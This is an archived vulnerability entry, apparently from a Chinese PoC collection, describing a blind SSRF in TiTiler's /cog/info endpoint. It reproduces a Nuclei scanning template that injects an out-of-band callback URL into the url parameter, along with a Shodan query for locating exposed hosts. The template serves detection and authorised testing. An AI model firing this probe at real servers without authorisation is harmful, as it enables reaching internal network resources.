---
title: 'titiler-ssrf: TiTiler - Blind Server Side Request Forgery'
cve: ''
severity: 高危
type: ''
vendor: ''
product: TiTiler
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/titiler-ssrf.yaml
biupoc_url: https://poc.biu.life/ti/lQQF6POeU7pna6B1JVtDpZPabzIypRqYCykE02aVi_Pyxpy5ekPEy72uCT0DXQomtzG4STdlAA2bAYhV-PzfmJVpTWnC8zV-oF2Xt4w
references:
- https://xbow.com/blog/xbow-titiler-lfi
- https://xbow.com/blog/xbow-titiler-rce
- https://cve.imfht.com/poc_detail/9204f879abbc9cd9a3f5147de1efe9ffac4c4007
- https://developmentseed.org/titiler/security/
- https://github.com/developmentseed/titiler
---

# titiler-ssrf: TiTiler - Blind Server Side Request Forgery

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lQQF6POeU7pna6B1JVtDpZPabzIypRqYCykE02aVi_Pyxpy5ekPEy72uCT0DXQomtzG4STdlAA2bAYhV-PzfmJVpTWnC8zV-oF2Xt4w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：TiTiler
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Blind SSRF vulnerability in TiTiler, a dynamic tile server for Cloud Optimized GeoTIFFs (COGs). The flaw lies in how the application handles the url parameter in the /cog/info endpoint, allowing attackers to make arbitrary internal or external HTTP requests.

## PoC

```yaml
id: titiler-ssrf

info:
  name: TiTiler - Blind Server Side Request Forgery
  author: xbow,DhiyaneshDK
  severity: high
  description: |
    Blind SSRF vulnerability in TiTiler, a dynamic tile server for Cloud Optimized GeoTIFFs (COGs). The flaw lies in how the application handles the url parameter in the /cog/info endpoint, allowing attackers to make arbitrary internal or external HTTP requests.
  reference:
    - https://xbow.com/blog/xbow-titiler-lfi/
  classification:
    cwe-id: CWE-918
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"TiTiler"
  tags: titiler,oast,obb,ssrf,vuln

http:
  - raw:
      - |
        GET /cog/info?url=http://{{interactsh-url}} HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 500'
          - 'contains(interactsh_protocol, "dns")'
          - 'contains(body, "<imageAttributes> in document")'
        condition: and
# digest: 490a00463044022012b96ad80a95b9d69b70ddf72019f44e54242e1a20eb398d95a2899bcff24bfd0220604f477f5da7b998e6b6281be0ea7afa145ce09b5fd79fab6ccf593b5cb862cb:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_titiler-ssrf-titiler-blind-server-side-request-forgery.yaml`](../../pocs/2025/2025_titiler-ssrf-titiler-blind-server-side-request-forgery.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/titiler-ssrf.yaml
- https://xbow.com/blog/xbow-titiler-lfi
- https://xbow.com/blog/xbow-titiler-rce
- https://cve.imfht.com/poc_detail/9204f879abbc9cd9a3f5147de1efe9ffac4c4007
- https://developmentseed.org/titiler/security/
- https://github.com/developmentseed/titiler
